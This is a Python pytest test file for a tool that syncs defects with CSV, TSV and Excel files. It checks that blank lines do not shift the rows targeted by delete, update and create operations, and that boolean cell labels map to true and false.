    def test_delete_after_a_blank_line_removes_the_right_defect(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
        suffix: str,
    ):
        sep = "\t" if suffix == ".tsv" else ","
        defect_path = tmp_path / f"defects{suffix}"
        defect_path.write_text(f"id{sep}title\n\nD-1{sep}Bug\nD-2{sep}Other\n", encoding="utf-8")

        position = self._position(defect_path, config, sync_context, "D-1")
        delete_defect_row(defect_path, config, position)

        df = read_data_frame_from_file_path(defect_path, config, sync_context, Protocol())
        assert [i for i in df["id"].tolist() if i] == ["D-2"]

    def test_update_past_a_blank_line_changes_the_right_defect(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
    ):
        defect_path = tmp_path / "defects.csv"
        defect_path.write_text("id,title\nD-1,Bug\n\nD-2,Other\nD-3,Third\n", encoding="utf-8")

        position = self._position(defect_path, config, sync_context, "D-2")
        write_defect_row(sync_context, defect_path, config, position, {"title": "Changed"})

        lines = defect_path.read_text(encoding="utf-8").splitlines()
        assert lines[1] == "D-1,Bug"
        assert lines[3] == "D-2,Changed"
        assert lines[4] == "D-3,Third"

    def test_a_blank_line_stays_where_it_was(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
    ):
        defect_path = tmp_path / "defects.csv"
        defect_path.write_text("id,title\nD-1,Bug\n\nD-2,Other\n", encoding="utf-8")

        write_defect_row(sync_context, defect_path, config, 0, {"title": "Changed"})

        lines = defect_path.read_text(encoding="utf-8").splitlines()
        assert len(lines) == 4
        assert is_blank_row(pd.Series(lines[2].split(",")))
        assert lines[3] == "D-2,Other"

    def test_a_blank_line_above_the_header_counts_for_the_line_numbers(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
    ):
        """`defects_data_header_line` and `defects_data_starting_line` are line numbers in
        the file, as Excel shows them, blank lines included."""
        defect_path = tmp_path / "defects.csv"
        defect_path.write_text("\nid,title\nD-1,Bug\n", encoding="utf-8")
        shifted = config.model_copy(
            update={"defects_data_header_line": 2, "defects_data_starting_line": 3}
        )

        df = read_data_frame_from_file_path(defect_path, shifted, sync_context, Protocol())
        write_defect_row(sync_context, defect_path, shifted, 0, {"title": "Changed"})

        assert df["id"].tolist() == ["D-1"]
        assert defect_path.read_text(encoding="utf-8").splitlines()[2] == "D-1,Changed"

    def test_create_after_a_blank_line_does_not_overwrite_a_defect(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
    ):
        defect_path = tmp_path / "defects.csv"
        defect_path.write_text("id,title\nD-1,Bug\n\nD-2,Other\n", encoding="utf-8")
        df = read_data_frame_from_file_path(defect_path, config, sync_context, Protocol())

        write_defect_row(sync_context, defect_path, config, len(df), {"id": "D-3", "title": "New"})

        lines = defect_path.read_text(encoding="utf-8").splitlines()
        assert lines[3] == "D-2,Other"
        assert lines[4] == "D-3,New"

    def test_a_blank_line_before_the_first_data_line_does_not_shift_the_target(
        self,
        tmp_path: Path,
        config: ExcelDefectClientConfig,
        sync_context: SyncContext,
    ):
        """The case from the review: data from line 3, line 2 left blank. The reader skipped
        line 2 as a line, the writer's grid had dropped it, and deleting D-1 deleted D-2."""
        defect_path = tmp_path / "defects.csv"
        defect_path.write_text("id,title\n\nD-1,Bug\nD-2,Other\n", encoding="utf-8")
        from_line_3 = config.model_copy(update={"defects_data_starting_line": 3})

        position = self._position(defect_path, from_line_3, sync_context, "D-1")
        delete_defect_row(defect_path, from_line_3, position)

        assert defect_path.read_text(encoding="utf-8").splitlines() == ["id,title", "", "D-2,Other"]


@pytest.mark.unit
class TestBooleanLabelsOnRead:
    """A boolean cell is matched the way the UDF definition is: trimmed, any case."""

    def test_labels_and_excel_booleans_map_to_true_and_false(
        self,
        config: ExcelDefectClientConfig,
    ):
        config.udfs = [
            UserDefinedAttributeConfig(
                name="isOpen", column=2, type=ValueType.BOOLEAN, trueValue="yes", falseValue="no"
            )
        ]
        df = pd.DataFrame({"isOpen": [" Yes", "YES", "no ", True, False, "True", "maybe", None]})

        map_boolean_values(config, df)

        assert df["isOpen"].tolist() == [
            "true",
            "true",
            "false",
            "true",
            "false",
            "true",
            "maybe",
            "",
        ]
